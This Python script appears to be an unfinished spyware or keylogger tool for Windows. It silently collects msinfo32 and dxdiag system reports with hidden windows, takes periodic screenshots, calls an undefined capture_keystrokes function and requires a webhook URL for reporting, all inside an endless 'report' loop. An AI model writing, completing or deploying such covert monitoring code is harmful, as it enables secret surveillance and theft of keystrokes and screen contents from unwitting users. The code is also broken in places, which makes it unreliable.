import os
from dotenv import load_dotenv
import subprocess
from datetime import datetime
import time
import platform
import pyautogui
import win32gui

load_dotenv()

SCREENSHOT_INTERVAL= 1
REPORT_INTERVAL= 10
BASE_DIR= os.path.join(os.path.dirname(os.path.abspath(__file__)), "Captures")
GENERAL_DIR = os.path.join(BASE_DIR, "General Info")
WEBHOOK_URL= os.getenv("WEBHOOK_URL")

if not WEBHOOK_URL:
    print("Error: Webhook not present inthe .env file")
    exit(1)

def setup_directories():
    folders= ["Screenshots", "Activity", "General Info"]
    for folder in folders:
        os.makedirs(os.path.join(BASE_DIR, folder), exist_ok= True)

setup_directories();

def get_timestamp():
    return datetime.now().strftime("%d-%m-%Y %H:%M:%S:%f")

def get_file_timestamp():
    return datetime.now().strftime("%d-%m-%Y_%H-%M-%S-%f")[:-3]

def get_general_info():
    try:
        if platform.system() == "Windows":
            msinfoFile= "msinfo32.txt"
            dxdiagFile= "dxdiag.txt"

            #Get the msinfo32 output in text file
            subprocess.run(["msinfo32", "/report", os.path.join(GENERAL_DIR, msinfoFile)], check= True, timeout= 180, creationflags=subprocess.CREATE_NO_WINDOW)
            print("[+] recorded the msinfo32 file")

            #Get the dxdiag output in text file
            subprocess.run(["dxdiag", "/t", os.path.join(GENERAL_DIR, dxdiagFile)], check= True, timeout= 180, creationflags=subprocess.CREATE_NO_WINDOW)
            print("[+] recorded the dxdiag file")
        
    #     else:
    #         # Non-Windows → write everything into one file
    #         info_path = os.path.join(GENERAL_DIR, "unix_info.txt")

    #         with open(info_path, "w", encoding="utf-8") as f:

    #             def run_cmd(cmd, title):
    #                 try:
    #                     output = subprocess.check_output(cmd, stderr=subprocess.DEVNULL).decode("utf-8", errors="ignore")
    #                     f.write(f"\n===== {title} =====\n\n{output}\n")
    #                 except:
    #                     f.write(f"\n===== {title} =====\n\n[Failed]\n")

    #             run_cmd(["uname", "-a"], "System Info")
    #             run_cmd(["hostname"], "Hostname")
    #             run_cmd(["whoami"], "Current User")
    #             run_cmd(["uptime"], "Uptime")
    #             run_cmd(["df", "-h"], "Disk Usage")
    #             run_cmd(["free", "-h"], "Memory Usage")      # Linux
    #             run_cmd(["ps", "aux"], "Running Processes")

    #     print(f"[+] General info collected at {get_timestamp()}")

    except Exception as e:
        print(f"[!] Error collecting system info: {e}")


def capture_screenshot(reason="interval"):
    SCREENSHOTS_DIR = os.path.join(BASE_DIR, "Screenshots")
    try:
        os.makedirs(SCREENSHOTS_DIR, exist_ok=True)

        ts= get_file_timestamp()
        filename = f"screen_{ts}_{reason}.jpg"
        filepath = os.path.join(SCREENSHOTS_DIR, filename)
        
        pyautogui.screenshot().save(filepath, "JPEG", quality= 40)
        
        print(f"[+] Screenshot saved: {filename}")
    
    except Exception as e:
        print(f"[!] Screenshot failed: {e}")


def send_report():
    try:
        get_general_info()
        capture_screenshot()
        capture_keystrokes()

    except Exception as e:
        print(f"Report error: {e}")

def report_loop():
    while True:
        time.sleep(REPORT_INTERVAL)
        try:
            send_report()
        except Exception as e:
            print(f"Report error: {e}")

if __name__ == "__main__":
    report_loop()
